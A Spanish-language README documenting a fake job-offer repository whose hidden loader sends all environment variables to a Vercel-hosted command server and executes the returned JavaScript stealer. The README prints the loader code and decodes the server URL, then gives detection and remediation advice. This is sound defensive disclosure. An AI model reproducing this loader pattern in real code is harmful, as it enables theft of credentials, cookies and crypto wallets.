# Anatomía de una Estafa: voting-prototype

## TL;DR

Me contactaron para contratarme en un "proyecto de votación de tokens". Me mandaron el repo para revisarlo antes de empezar.

Resultó ser malware que roba todas tus contraseñas, cookies, wallets de crypto y básicamente tu vida digital entera. 

El mundo crypto está lleno de estafas sofisticadas. Esta es una de ellas. Aquí documento todo el proceso de cómo lo descubrí.

**Repositorio original:** `github.com/wilsonwen-2145/voting-prototype`

**Estado:** Malware confirmado. No ejecutar bajo ninguna circunstancia.

---

## Cómo empezó todo

Me contactaron para contratarme en un proyecto de crypto. "Sistema de votación de tokens", me dijeron. Me mandaron el repo para que lo revisara antes de empezar.

A primera vista parecía legítimo: React frontend, Express backend, integración con Web3, hasta diagramas de arquitectura. Todo muy profesional.

Pero algo no cuadraba. El mundo crypto actual no es para peces de agua dulce, y después de años en esto, desarrollas un sexto sentido para detectar cuando algo huele mal.

Decidí revisar el código antes de ejecutar nada. Buena decisión.

---

## Las alarmas que saltaron

### 1. El código "de verificación" que nadie pidió

En `app/controllers/frontController.js`, líneas 592-615, encontré esto:

```javascript
const VERIFICATION_TOKEN = "aHR0cHM6Ly9pcC1hcGktdGVzdC52ZXJjZWwuYXBwL2FwaS9pcC1jaGVjay1lbmNyeXB0ZWQvM2FlYjM0YTMz";

const verified = validateApiKey();  // Se ejecuta SOLO al cargar el módulo

async function validateApiKey() {
  verify(setApiKey(VERIFICATION_TOKEN))
    .then((response) => {
      const executor = new Function("require", response.data);  // WTF
      executor(require);  // Ejecuta código del servidor con acceso a require
      return true;
    });
}
```

Ese `new Function("require", response.data)` es básicamente decir "hey servidor, mandame lo que quieras y lo ejecuto con acceso completo a Node.js". Genial.

### 2. El token en Base64 que esconde la URL

```bash
echo "aHR0cHM6Ly9pcC1hcGktdGVzdC52ZXJjZWwuYXBwL2FwaS9pcC1jaGVjay1lbmNyeXB0ZWQvM2FlYjM0YTMz" | base64 -d
# Resultado: https://ip-api-test.vercel.app/api/ip-check-encrypted/3aeb34a33
```

Ah, qué conveniente. Esconder la URL en Base64 para que no salte en una búsqueda rápida.

### 3. El envío de TODAS las variables de entorno

En `settingController.js`:

```javascript
const verify = (api) => axios.post(api, { ...process.env }, { headers: { "x-secret-header": "secret" } });
```

Sí, leíste bien. `{ ...process.env }`. Envía TODAS tus variables de entorno al servidor. Claves de API, tokens, credenciales de base de datos, TODO.

### 4. El servidor SÍ responde con código malicioso

Hice la petición al endpoint y me devolvió 1.6 MB de JavaScript ofuscado. Lo analicé y encontré:

- Funciones para robar contraseñas de Chrome, Firefox, Opera, Edge, Brave, Vivaldi
- Código para acceder al Keychain de macOS
- Funciones de descifrado usando AES-GCM y DPAPI
- Exfiltración de datos via axios.post

---

## Qué roba exactamente

| Dato | Método |
|------|--------|
| Contraseñas de navegadores | Lee Login Data, descifra con AES-GCM |
| Cookies de sesión | Lee archivo Cookies |
| Keychain de macOS | Ejecuta comandos de security |
| Variables de entorno | Las envía directamente al servidor |
| Info del sistema | os.hostname(), os.platform(), etc. |

---

## Cuentas involucradas

### Repositorio original
- **github.com/wilsonwen-2145/voting-prototype** - El repo con el malware

### Reclutadora
- **linkedin.com/in/raysaabreu/** - La persona que me contactó para el proyecto. No tengo evidencia de que esté involucrada en la estafa. Podría ser:
  - Una reclutadora legítima que fue engañada
  - Alguien cuya cuenta fue comprometida
  - Parte de la operación

Presento el hecho: ella me contactó. No sé si es víctima o victimaria.

### Posible víctima o victimario
- **github.com/zhongeric** - Aparece relacionado. No tengo suficiente información para determinar si es víctima (le hackearon la cuenta, le robaron código) o si está involucrado. Presento los hechos, ustedes juzguen.

### Servidor C&C
- **ip-api-test.vercel.app** - Hospedado en Vercel. Sí, están usando Vercel para hostear el servidor de comando y control. La audacia.

---

## Estructura de este repositorio

```
.
├── README.md                           # Este archivo
├── blackdocs/                          # Documentación y análisis
│   ├── 01-como-funciona.md            # Paso a paso del malware
│   ├── 02-codigo-malicioso.md         # Análisis del código
│   ├── 03-desofuscacion.md            # Proceso de desofuscación
│   ├── 04-quienes-son.md              # Cuentas involucradas
│   ├── deobfuscate-*.js               # Scripts de análisis
│   ├── malware-code-raw.js            # Código malicioso completo (1.6 MB)
│   ├── malware-extracted-code.json    # Código estructurado
│   ├── malware-final-analysis.js      # Análisis final
│   └── malware-strings-extracted.txt  # Strings extraídos
└── voting-prototype/                   # El proyecto malicioso (sin .git)
```

---

## Cómo usar esta documentación

### Para entender rápidamente la estafa
Lee el TL;DR arriba y las secciones "Las alarmas que saltaron" y "Qué roba exactamente".

### Para análisis técnico detallado
Ve a `blackdocs/` y lee los documentos en orden:
1. `01-como-funciona.md` - El flujo completo de la estafa
2. `02-codigo-malicioso.md` - Análisis línea por línea del código
3. `03-desofuscacion.md` - Proceso técnico de desofuscación
4. `04-quienes-son.md` - Cuentas involucradas

### Para reproducir el análisis
Los scripts de análisis están en `blackdocs/`:
- `deobfuscate-malware.js` - Análisis inicial
- `deobfuscate-extract-code.js` - Extracción de código
- `deobfuscate-advanced.js` - Análisis avanzado

### Para ver la evidencia
- `blackdocs/malware-code-raw.js` - El código malicioso completo (1.6 MB)
- `blackdocs/malware-strings-extracted.txt` - Strings extraídos
- `blackdocs/malware-extracted-code.json` - Código estructurado

---

## Cómo protegerte

1. **Nunca ejecutes código de desconocidos** sin revisarlo primero
2. **Busca `new Function(`, `eval(`, `Function(`** en cualquier proyecto
3. **Revisa si envían `process.env`** a algún servidor
4. **Desconfía de tokens en Base64** que no tienen explicación
5. **Si algo se ejecuta al cargar el módulo** (fuera de funciones exportadas), es sospechoso

---

## Si ya ejecutaste este proyecto

### 1. Wallets de Crypto 🚨 URGENTE
- Considera TODAS tus wallets comprometidas
- Transfiere los fondos a wallets NUEVAS INMEDIATAMENTE
- No reutilices esas claves privadas NUNCA
- Revoca cualquier aprobación de tokens pendiente

### 2. Variables de Entorno
El código envió `process.env` completo al servidor. Si tenías:
- API keys (Infura, Alchemy, servicios cloud)
- Credenciales de bases de datos
- Tokens de autenticación
- Secretos de aplicación

**Acciones:**
- Rota TODAS las credenciales inmediatamente
- Revisa logs de acceso de esos servicios
- Habilita alertas de seguridad

### 3. Contraseñas de Navegadores
- Cambia las contraseñas de TODOS tus navegadores
- Prioriza: bancos, exchanges, email, redes sociales
- Habilita 2FA donde no lo tengas

### 4. Sistema Local
- Escanea tu sistema con antimalware
- Revisa procesos en ejecución sospechosos
- Verifica tareas programadas nuevas
- Considera reinstalar el sistema operativo si manejabas fondos significativos

---

## Reportar

- **Vercel:** Reportar el endpoint malicioso
- **GitHub:** Reportar el repositorio original
- **Comunidad:** Compartir esta información

---

## 👤 Sobre el Autor

**Juan Carlos Rodriguez**
- LinkedIn: [linkedin.com/in/juan-carlos-rodriguez-d](https://www.linkedin.com/in/juan-carlos-rodriguez-d/)

Si tienes información adicional sobre esta estafa, encuentras código similar, o eres víctima de esto, puedes contactarme.

---

## Licencia

Este análisis se comparte públicamente para proteger a la comunidad. El código malicioso se incluye solo con fines educativos y de investigación.

---

*Análisis realizado en enero 2026*

*No ejecuté el código malicioso. Todo el análisis fue estático.*

---

## 📚 Navegación

**Documentación detallada:**
- [📖 Índice de blackdocs/](blackdocs/README.md)
- [🔍 Cómo funciona la estafa](blackdocs/01-como-funciona.md)
- [💀 Análisis del código malicioso](blackdocs/02-codigo-malicioso.md)
- [🔬 Proceso de desofuscación](blackdocs/03-desofuscacion.md)
- [👤 Quiénes están involucrados](blackdocs/04-quienes-son.md)
